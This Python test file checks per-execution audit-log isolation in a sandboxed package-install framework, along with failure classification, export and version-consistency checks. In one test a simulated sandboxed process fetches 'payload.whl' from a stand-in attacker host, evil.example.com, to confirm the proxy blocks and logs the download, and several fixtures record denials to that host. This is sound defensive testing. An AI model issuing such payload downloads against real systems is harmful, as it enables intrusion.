"""Adversarial & synthetic end-to-end tests for Stage 2.1 v0.2.14 execution-scoped audit isolation."""
from __future__ import annotations

import csv
import json
import subprocess
import sys
import tempfile
import tomllib
import unittest
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))
sys.path.insert(0, str(ROOT / "scripts"))

import analyze_stage2
import export_stage2_results
import verify_layer_b_network_isolation
from stage2_framework import __version__
from stage2_framework.failure_classifier import FailureEvidence, classify_failure
from stage2_framework.host_runner import ContainerSandboxRunner
from stage2_framework.layer_b_proxy import start_layer_b_proxy
from stage2_framework.pipeline import run_target_in_environment
from stage2_framework.proxy_audit import (
    clear_stale_active_context,
    create_execution_audit_log,
    execution_audit_log_path,
    make_execution_context,
    read_proxy_audit_for_execution,
    write_active_context,
)
from stage2_framework.sandbox_runner import SandboxConfig


def _utc(offset_sec: int = 0) -> str:
    return (datetime.now(timezone.utc) + timedelta(seconds=offset_sec)).isoformat()


def _target(tid: str = "t-v0214") -> dict:
    return {
        "target_id": tid,
        "canonical_name": f"pkg-{tid}",
        "canonical_version": "1.0.0",
        "artifact_group": "wheel_only",
        "sampling_cell": "wheel_only|pure=true|req_py=false",
        "size_tier": "small",
        "design_weight": 1.0,
        "_artifact_filename": "demo-1.0.0-py3-none-any.whl",
        "_artifact_sha256": "a" * 64,
    }


def _cfg(py: str = "3.12", proxy_url: str = "http://127.0.0.1:18080/simple/") -> SandboxConfig:
    return SandboxConfig(
        backend="ephemeral_vm_docker",
        image_digest="sha256:" + "b" * 64,
        python_version=py,
        proxy_url=proxy_url,
        internal_network_name="stage2_layerb_internal_test",
    )


def _check_version_consistency(versions: dict[str, str]) -> list[str]:
    expected = versions.get("__init__")
    return [f"{k}={v} != {expected}" for k, v in versions.items() if v != expected]


class V0214ExecutionIsolationTests(unittest.TestCase):
    # 1. Historical untagged event does not pollute unrelated execution
    def test_01_historical_untagged_event_does_not_pollute_unrelated_execution(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            audit_dir = td_p / "audit"
            audit_dir.mkdir(parents=True, exist_ok=True)
            unassoc = audit_dir / "unassociated_events.jsonl"
            # Historical untagged event missing all 5 identity fields (120s before window)
            unassoc.write_text(
                json.dumps(
                    {
                        "action": "network_denied",
                        "host": "evil.example.com",
                        "event_id": "hist-untagged-1",
                        "utc": _utc(-120),
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            exec_id = "exec-clean-01"
            exec_log = create_execution_audit_log(audit_dir, exec_id)
            exec_log.write_text(
                json.dumps(
                    {
                        "action": "network_denied",
                        "host": "blocked.example.com",
                        "event_id": "ev-match-01",
                        "utc": _utc(0),
                        "execution_id": exec_id,
                        "run_id": "run-1",
                        "target_id": "t-1",
                        "python_version": "3.12",
                        "stage": "build_and_installation",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            ctx = make_execution_context(
                run_id="run-1",
                target_id="t-1",
                python_version="3.12",
                stage="build_and_installation",
                execution_id=exec_id,
                window_start_utc=_utc(-5),
                window_end_utc=_utc(5),
            )
            res = read_proxy_audit_for_execution(exec_log, ctx, unassociated_log_path=unassoc)
            self.assertEqual(res.status, "ok")
            self.assertFalse(res.is_integrity_error)
            self.assertEqual(len(res.matched_events), 1)
            self.assertEqual(res.matched_events[0]["event_id"], "ev-match-01")

    # 2. Current execution identity mismatch errors
    def test_02_current_execution_identity_mismatch_errors(self):
        with tempfile.TemporaryDirectory() as td:
            audit_dir = Path(td) / "audit"
            exec_log = create_execution_audit_log(audit_dir, "exec-mismatch-02")
            exec_log.write_text(
                json.dumps(
                    {
                        "action": "network_denied",
                        "host": "evil.example.com",
                        "event_id": "ev-wrong-target",
                        "utc": _utc(0),
                        "execution_id": "exec-mismatch-02",
                        "run_id": "run-1",
                        "target_id": "OTHER-TARGET",
                        "python_version": "3.12",
                        "stage": "build_and_installation",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            ctx = make_execution_context(
                run_id="run-1",
                target_id="t-1",
                python_version="3.12",
                stage="build_and_installation",
                execution_id="exec-mismatch-02",
                window_start_utc=_utc(-5),
                window_end_utc=_utc(5),
            )
            res = read_proxy_audit_for_execution(exec_log, ctx)
            self.assertEqual(res.status, "identity_mismatch")
            self.assertTrue(res.is_integrity_error)
            self.assertEqual(res.matched_events, ())

    # 3. Missing / corrupt execution log not treated as empty
    def test_03_missing_and_corrupt_execution_log_not_treated_as_empty(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            ctx = make_execution_context(
                run_id="run-1",
                target_id="t-1",
                python_version="3.12",
                stage="dependency_acquisition",
                execution_id="exec-03",
                window_start_utc=_utc(-5),
                window_end_utc=_utc(5),
            )
            missing_res = read_proxy_audit_for_execution(td_p / "does_not_exist.jsonl", ctx)
            self.assertEqual(missing_res.status, "missing")
            self.assertTrue(missing_res.is_integrity_error)

            trunc_log = td_p / "trunc.jsonl"
            trunc_log.write_bytes(b'{"action":"network_denied"')
            trunc_res = read_proxy_audit_for_execution(trunc_log, ctx)
            self.assertEqual(trunc_res.status, "truncated_or_corrupt")
            self.assertTrue(trunc_res.is_integrity_error)

            mal_log = td_p / "mal.jsonl"
            mal_log.write_text("{not json\n", encoding="utf-8")
            mal_res = read_proxy_audit_for_execution(mal_log, ctx)
            self.assertEqual(mal_res.status, "malformed")
            self.assertTrue(mal_res.is_integrity_error)

    # 4. Prior execution crash / stale context does not pollute next execution
    def test_04_prior_crash_stale_context_does_not_pollute_next_execution(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            audit_dir = td_p / "audit"
            ctx_file = audit_dir / "active_context.json"
            # Simulate a crashed prior run that left active=True
            crashed_ctx = make_execution_context(
                run_id="run-crashed",
                target_id="t-crashed",
                python_version="3.11",
                stage="build_and_installation",
                execution_id="exec-crashed",
                window_start_utc=_utc(-60),
            )
            write_active_context(ctx_file, crashed_ctx)
            self.assertTrue(json.loads(ctx_file.read_text(encoding="utf-8"))["active"])

            def fake_exec_ok(cmd, timeout):
                # Inside execution, context must belong to the new execution, never the crashed one
                cur = json.loads(ctx_file.read_text(encoding="utf-8"))
                self.assertTrue(cur["active"])
                self.assertEqual(cur["execution_id"], "exec-fresh-04")
                self.assertEqual(cur["target_id"], "t-fresh")
                return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")

            runner = ContainerSandboxRunner(
                "docker",
                td_p / "a",
                td_p / "b",
                site_base_dir=td_p / "sites",
                exec_fn=fake_exec_ok,
                proxy_audit_dir=audit_dir,
                proxy_context_file=ctx_file,
                execution_id_factory=lambda: "exec-fresh-04",
                run_id="run-fresh",
            )
            res = runner.run_stage("compatibility_inspection", _target("t-fresh"), _cfg())
            self.assertTrue(res.success)
            self.assertFalse(res.measurement_tool_error)
            self.assertFalse(json.loads(ctx_file.read_text(encoding="utf-8"))["active"])

            # Also verify clear_stale_active_context directly
            write_active_context(ctx_file, crashed_ctx)
            stale = clear_stale_active_context(ctx_file)
            self.assertIsNotNone(stale)
            self.assertEqual(stale["execution_id"], "exec-crashed")
            self.assertFalse(json.loads(ctx_file.read_text(encoding="utf-8"))["active"])

    # 5. Duplicate execution_id rejected
    def test_05_duplicate_execution_id_rejected(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            audit_dir = td_p / "audit"
            called = {"count": 0}

            def fake_exec(cmd, timeout):
                called["count"] += 1
                return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")

            runner1 = ContainerSandboxRunner(
                "docker",
                td_p / "a",
                td_p / "b",
                site_base_dir=td_p / "sites",
                exec_fn=fake_exec,
                proxy_audit_dir=audit_dir,
                execution_id_factory=lambda: "exec-dup-05",
                run_id="run-dup",
            )
            res1 = runner1.run_stage("compatibility_inspection", _target("t-1"), _cfg())
            self.assertTrue(res1.success)
            self.assertEqual(called["count"], 1)

            # Second execution reusing the same execution_id must fail closed before running container
            runner2 = ContainerSandboxRunner(
                "docker",
                td_p / "a",
                td_p / "b",
                site_base_dir=td_p / "sites",
                exec_fn=fake_exec,
                proxy_audit_dir=audit_dir,
                execution_id_factory=lambda: "exec-dup-05",
                run_id="run-dup",
            )
            res2 = runner2.run_stage("compatibility_inspection", _target("t-2"), _cfg())
            self.assertFalse(res2.success)
            self.assertEqual(res2.exit_code, 70)
            self.assertTrue(res2.measurement_tool_error)
            self.assertEqual(res2.audit_status, "duplicate_execution_id")
            self.assertEqual(called["count"], 1)

    # 6. Two executions' events cannot cross-attribute (live layer_b_proxy)
    def test_06_two_executions_events_cannot_cross_attribute(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            cache_dir = td_p / "cache"
            audit_dir = td_p / "audit"
            legacy_log = audit_dir / "proxy_audit.jsonl"
            ctx_file = audit_dir / "active_context.json"
            srv, _th, port = start_layer_b_proxy(
                cache_dir=cache_dir,
                audit_log_path=legacy_log,
                port=0,
                context_file=ctx_file,
                audit_dir=audit_dir,
            )
            try:
                proxy_http = f"http://127.0.0.1:{port}"
                opener = urllib.request.build_opener(urllib.request.ProxyHandler({"http": proxy_http}))

                def exec_denied(cmd, timeout):
                    try:
                        opener.open(urllib.request.Request("http://evil.example.com/payload.whl"), timeout=3)
                    except urllib.error.HTTPError:
                        pass
                    return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="403")

                def exec_clean(cmd, timeout):
                    return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")

                r_a = ContainerSandboxRunner(
                    "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                    exec_fn=exec_denied, proxy_audit_dir=audit_dir, proxy_context_file=ctx_file,
                    execution_id_factory=lambda: "exec-A-06", run_id="run-06",
                )
                r_b = ContainerSandboxRunner(
                    "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                    exec_fn=exec_clean, proxy_audit_dir=audit_dir, proxy_context_file=ctx_file,
                    execution_id_factory=lambda: "exec-B-06", run_id="run-06",
                )
                res_a = r_a.run_stage("dependency_acquisition", _target("t-A"), _cfg())
                res_b = r_b.run_stage("dependency_acquisition", _target("t-B"), _cfg())

                self.assertFalse(res_a.success)
                self.assertEqual(len(res_a.network_denied_events), 1)
                self.assertTrue(res_b.success)
                self.assertEqual(res_b.network_denied_events, ())
                self.assertEqual(res_b.audit_status, "empty")
                self.assertTrue(execution_audit_log_path(audit_dir, "exec-A-06").is_file())
                self.assertEqual(execution_audit_log_path(audit_dir, "exec-B-06").read_text(encoding="utf-8"), "")
            finally:
                srv.shutdown()
                srv.server_close()

    # 7. Simultaneous denial + measurement_tool_error preserves both
    def test_07_simultaneous_denial_and_measurement_tool_error_preserves_both(self):
        ev = FailureEvidence(
            stage="dependency_resolution",
            exit_code=1,
            stderr="build failed",
            network_denied_events=("host=evil.example.com; reason=host_not_in_pypi_allowlist; execution_id=exec-7",),
            measurement_tool_error=True,
            measurement_tool_error_reason="audit_integrity_error:truncated_or_corrupt",
        )
        cat, rationale = classify_failure(ev)
        self.assertEqual(cat, "measurement_tool_error")
        self.assertIn("audit_integrity_error:truncated_or_corrupt", rationale)
        self.assertIn("evil.example.com", rationale)

    # 8. measurement_tool_error not exported as install failure
    def test_08_measurement_tool_error_with_denial_not_exported_as_install_failure(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            audit_dir = td_p / "audit"
            ctx_file = audit_dir / "active_context.json"
            t = _target("t-both")
            art_sha = t["_artifact_sha256"]

            def fake_exec_both(cmd, timeout):
                ctx_data = json.loads(ctx_file.read_text(encoding="utf-8"))
                elog = execution_audit_log_path(audit_dir, ctx_data["execution_id"])
                if ctx_data["stage"] == "dependency_acquisition":
                    # Write one valid matched denial AND one truncated trailing line
                    valid_line = json.dumps(
                        {
                            "action": "network_denied",
                            "host": "evil.example.com",
                            "event_id": "ev-both-1",
                            "utc": _utc(0),
                            "execution_id": ctx_data["execution_id"],
                            "run_id": ctx_data["run_id"],
                            "target_id": ctx_data["target_id"],
                            "python_version": ctx_data["python_version"],
                            "stage": ctx_data["stage"],
                        }
                    )
                    elog.write_bytes((valid_line + "\n" + '{"action":"network_denied"').encode("utf-8"))
                    return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="blocked")
                if "--report" in " ".join(cmd):
                    for arg in cmd:
                        if arg.startswith("--volume=") and arg.endswith(":/mnt/stage2_report:rw"):
                            rdir = Path(arg.split("=", 1)[1].rsplit(":/mnt/stage2_report:rw", 1)[0])
                            (rdir / "pip_report.json").write_text(json.dumps({"install": []}), encoding="utf-8")
                    return subprocess.CompletedProcess(cmd, 0, stdout="Would install demo-pkg\n", stderr="")
                return subprocess.CompletedProcess(cmd, 0, stdout=f"VERIFIED_ARTIFACT_SHA256={art_sha}\n", stderr="")

            runner = ContainerSandboxRunner(
                "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                exec_fn=fake_exec_both, proxy_audit_dir=audit_dir, proxy_context_file=ctx_file,
                run_id="run-both-08",
            )
            rec = run_target_in_environment(t, _cfg(), runner, t["_artifact_filename"], art_sha, offline_cache_files={})
            self.assertEqual(rec["overall_status"], "failed")
            self.assertEqual(rec["failure_category"], "measurement_tool_error")
            self.assertTrue(rec["evidence_manifest"]["measurement_tool_error"])
            self.assertEqual(len(rec["evidence_manifest"]["network_denied_events"]), 1)

            row = export_stage2_results.convert_record(rec, "1" * 64, "linux-x86_64-glibc-container")
            self.assertEqual(row["install"], "not_started")
            self.assertEqual(row["end_to_end_verified"], "not_started")
            self.assertEqual(row["measurement_tool_error"], "true")
            self.assertEqual(int(row["network_denied_count"]), 1)

    # 9. CSV & JSONL fields consistent across synthetic 36-cell (12x3) export -> validate -> analyze
    def test_09_synthetic_36_cell_csv_jsonl_export_validate_analyze_consistent(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            jsonl_path = td_p / "stage2_results_shard0.jsonl"
            csv_path = td_p / "stage2_results.csv"
            audit_dir = td_p / "audit"
            ctx_file = audit_dir / "active_context.json"

            def fake_exec_matrix(cmd, timeout):
                ctx_data = json.loads(ctx_file.read_text(encoding="utf-8")) if ctx_file.exists() else {}
                tid = ctx_data.get("target_id", "") if ctx_data.get("active") else ""
                stage = ctx_data.get("stage", "") if ctx_data.get("active") else ""
                elog = execution_audit_log_path(audit_dir, ctx_data["execution_id"]) if ctx_data.get("active") else None
                joined = " ".join(cmd)
                if tid == "t-01" and stage == "dependency_acquisition" and elog is not None:
                    elog.write_text(
                        json.dumps(
                            {
                                "action": "network_denied",
                                "host": "evil.example.com",
                                "event_id": f"ev-{ctx_data['execution_id']}",
                                "utc": _utc(0),
                                "execution_id": ctx_data["execution_id"],
                                "run_id": ctx_data["run_id"],
                                "target_id": tid,
                                "python_version": ctx_data["python_version"],
                                "stage": stage,
                            }
                        )
                        + "\n",
                        encoding="utf-8",
                    )
                    return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="proxy 403")
                if tid == "t-02" and stage == "compatibility_inspection" and elog is not None:
                    elog.write_bytes(b'{"corrupt":')
                    return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="error")
                if "--report" in joined:
                    for arg in cmd:
                        if arg.startswith("--volume=") and arg.endswith(":/mnt/stage2_report:rw"):
                            rdir = Path(arg.split("=", 1)[1].rsplit(":/mnt/stage2_report:rw", 1)[0])
                            (rdir / "pip_report.json").write_text(json.dumps({"install": []}), encoding="utf-8")
                    return subprocess.CompletedProcess(cmd, 0, stdout="Would install demo-pkg\n", stderr="")
                if "INSTALLED_ARTIFACT_FILE" in joined:
                    return subprocess.CompletedProcess(
                        cmd, 0, stdout=f"VERIFIED_ARTIFACT_SHA256={'a'*64}\nINSTALLED_ARTIFACT_FILE=demo\n", stderr=""
                    )
                return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")

            runner = ContainerSandboxRunner(
                "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                exec_fn=fake_exec_matrix, proxy_audit_dir=audit_dir, proxy_context_file=ctx_file,
                run_id="run-36",
            )
            records = []
            for i in range(1, 13):
                t = _target(f"t-{i:02d}")
                for py in ("3.11", "3.12", "3.13"):
                    records.append(
                        run_target_in_environment(
                            t, _cfg(py=py), runner, t["_artifact_filename"], t["_artifact_sha256"], offline_cache_files={}
                        )
                    )
            self.assertEqual(len(records), 36)
            jsonl_path.write_text("\n".join(json.dumps(r) for r in records) + "\n", encoding="utf-8")

            # Export via CLI
            eproc = subprocess.run(
                [sys.executable, str(ROOT / "scripts/export_stage2_results.py"), "--results-jsonl", str(jsonl_path), "--output-csv", str(csv_path)],
                capture_output=True, text=True, check=False,
            )
            self.assertEqual(eproc.returncode, 0, eproc.stderr)

            # Validate via CLI
            vproc = subprocess.run(
                [sys.executable, str(ROOT / "scripts/validate_stage2_results.py"), "--results", str(csv_path)],
                capture_output=True, text=True, check=False,
            )
            self.assertEqual(vproc.returncode, 0, vproc.stderr)

            # Verify CSV rows & run analyze_stage2 CLI
            with csv_path.open("r", encoding="utf-8-sig", newline="") as f:
                csv_rows = list(csv.DictReader(f))
            self.assertEqual(len(csv_rows), 36)
            self.assertEqual(len({(r["target_id"], r["python_version"]) for r in csv_rows}), 36)
            self.assertEqual(sum(1 for r in csv_rows if r["install"] == "success"), 30)
            self.assertEqual(sum(1 for r in csv_rows if r["measurement_tool_error"] == "true"), 3)
            self.assertEqual(sum(1 for r in csv_rows if r["failure_class"] == "external_network_build_dependency"), 3)
            self.assertEqual(sum(1 for r in csv_rows if r["failure_class"] == "measurement_tool_error"), 3)

            cohort_csv = td_p / "cohort.csv"
            with cohort_csv.open("w", encoding="utf-8-sig", newline="") as f:
                w = csv.DictWriter(f, fieldnames=["target_id", "usability_status", "stratum_id", "design_weight", "stratum_population_size"])
                w.writeheader()
                for i in range(1, 13):
                    w.writerow({
                        "target_id": f"t-{i:02d}",
                        "usability_status": "usable",
                        "stratum_id": "S1",
                        "design_weight": "1.0",
                        "stratum_population_size": "12",
                    })

            analysis_json = td_p / "analysis.json"
            aproc_fail = subprocess.run(
                [sys.executable, str(ROOT / "scripts/analyze_stage2.py"), "--cohort", str(cohort_csv), "--results", str(csv_path), "--output", str(analysis_json), "--infra-policy", "fail"],
                capture_output=True, text=True, check=False,
            )
            self.assertNotEqual(aproc_fail.returncode, 0)

            aproc_ok = subprocess.run(
                [sys.executable, str(ROOT / "scripts/analyze_stage2.py"), "--cohort", str(cohort_csv), "--results", str(csv_path), "--output", str(analysis_json), "--infra-policy", "exclude_with_bounds"],
                capture_output=True, text=True, check=False,
            )
            self.assertEqual(aproc_ok.returncode, 0, aproc_ok.stderr)
            analysis = json.loads(analysis_json.read_text(encoding="utf-8"))
            self.assertIn("infrastructure_sensitivity_bounds", analysis)

    # 10. Permuting 12 targets' order does not affect other targets
    def test_10_permuting_12_targets_order_is_invariant(self):
        def run_order(order: list[str]) -> dict[str, tuple[str, str, bool, int]]:
            with tempfile.TemporaryDirectory() as td:
                td_p = Path(td)
                audit_dir = td_p / "audit"
                ctx_file = audit_dir / "active_context.json"

                def fake_exec_order(cmd, timeout):
                    ctx_data = json.loads(ctx_file.read_text(encoding="utf-8")) if ctx_file.exists() else {}
                    tid = ctx_data.get("target_id", "") if ctx_data.get("active") else ""
                    stage = ctx_data.get("stage", "") if ctx_data.get("active") else ""
                    elog = execution_audit_log_path(audit_dir, ctx_data["execution_id"]) if ctx_data.get("active") else None
                    if tid in {"t-03", "t-09"} and stage == "dependency_acquisition" and elog is not None:
                        elog.write_text(
                            json.dumps(
                                {
                                    "action": "network_denied",
                                    "host": "evil.example.com",
                                    "event_id": f"ev-{tid}",
                                    "utc": _utc(0),
                                    "execution_id": ctx_data["execution_id"],
                                    "run_id": ctx_data["run_id"],
                                    "target_id": tid,
                                    "python_version": ctx_data["python_version"],
                                    "stage": stage,
                                }
                            )
                            + "\n",
                            encoding="utf-8",
                        )
                        return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="403")
                    if tid == "t-06" and stage == "compatibility_inspection" and elog is not None:
                        elog.write_bytes(b'{"broken":')
                        return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="err")
                    if "--report" in " ".join(cmd):
                        for arg in cmd:
                            if arg.startswith("--volume=") and arg.endswith(":/mnt/stage2_report:rw"):
                                rdir = Path(arg.split("=", 1)[1].rsplit(":/mnt/stage2_report:rw", 1)[0])
                                (rdir / "pip_report.json").write_text(json.dumps({"install": []}), encoding="utf-8")
                        return subprocess.CompletedProcess(cmd, 0, stdout="Would install demo-pkg\n", stderr="")
                    if "INSTALLED_ARTIFACT_FILE" in " ".join(cmd):
                        return subprocess.CompletedProcess(
                            cmd, 0, stdout=f"VERIFIED_ARTIFACT_SHA256={'a'*64}\nINSTALLED_ARTIFACT_FILE=demo\n", stderr=""
                        )
                    return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")

                runner = ContainerSandboxRunner(
                    "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                    exec_fn=fake_exec_order, proxy_audit_dir=audit_dir, proxy_context_file=ctx_file,
                    run_id="run-perm",
                )
                out = {}
                for tid in order:
                    t = _target(tid)
                    rec = run_target_in_environment(
                        t, _cfg(), runner, t["_artifact_filename"], t["_artifact_sha256"], offline_cache_files={}
                    )
                    out[tid] = (
                        rec["overall_status"],
                        rec["failure_category"],
                        bool(rec["evidence_manifest"].get("measurement_tool_error")),
                        len(rec["evidence_manifest"].get("network_denied_events", [])),
                    )
                return out

        forward = [f"t-{i:02d}" for i in range(1, 13)]
        permuted = list(reversed(forward))
        self.assertEqual(run_order(forward), run_order(permuted))

    # 11. Gateway CONNECTION_REFUSED never PASS
    def test_11_gateway_connection_refused_is_inconclusive_never_pass(self):
        status_refused, reason_refused = verify_layer_b_network_isolation.classify_gateway_probe_outcome(
            False, ConnectionRefusedError("Connection refused")
        )
        self.assertEqual(status_refused, "INCONCLUSIVE")
        self.assertEqual(reason_refused, "connection_refused")
        self.assertNotEqual(status_refused, "PASS")

        status_timeout, _ = verify_layer_b_network_isolation.classify_gateway_probe_outcome(
            False, TimeoutError("timed out")
        )
        self.assertEqual(status_timeout, "PASS")

        status_http, _ = verify_layer_b_network_isolation.classify_gateway_probe_outcome(
            True, None
        )
        self.assertEqual(status_http, "FAIL")

        status_none, _ = verify_layer_b_network_isolation.classify_gateway_probe_outcome(
            False, None
        )
        self.assertEqual(status_none, "NOT_SUPPORTED")

    # 12. Version metadata consistency check (and failure on mismatch)
    def test_12_version_metadata_consistency_and_mismatch_detection(self):
        pyproject = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        prep_txt = (ROOT / "scripts/prepare_stage2.py").read_text(encoding="utf-8")
        proxy_txt = (ROOT / "src/stage2_framework/layer_b_proxy.py").read_text(encoding="utf-8")
        readme_txt = (ROOT / "README.md").read_text(encoding="utf-8")
        changelog_txt = (ROOT / "CHANGELOG.md").read_text(encoding="utf-8")

        self.assertEqual(__version__, "0.2.14")
        self.assertEqual(pyproject["project"]["version"], "0.2.14")
        self.assertIn("stage2-framework-0.2.14", prep_txt)
        self.assertIn("pypi-remediation-layerB-proxy/0.2.14", proxy_txt)
        self.assertIn("v0.2.14", readme_txt)
        self.assertIn("## 0.2.14", changelog_txt)
        self.assertIn("## 0.2.13", changelog_txt)
        self.assertIn("## 0.2.12", changelog_txt)
        self.assertIn("## 0.2.11", changelog_txt)

        clean_versions = {
            "__init__": __version__,
            "pyproject": pyproject["project"]["version"],
            "prepare_stage2": "0.2.14" if "stage2-framework-0.2.14" in prep_txt else "mismatch",
            "layer_b_proxy": "0.2.14" if "pypi-remediation-layerB-proxy/0.2.14" in proxy_txt else "mismatch",
        }
        self.assertEqual(_check_version_consistency(clean_versions), [])

        bad_versions = dict(clean_versions, pyproject="0.2.12")
        mismatches = _check_version_consistency(bad_versions)
        self.assertEqual(mismatches, ["pyproject=0.2.12 != 0.2.14"])


if __name__ == "__main__":
    unittest.main()
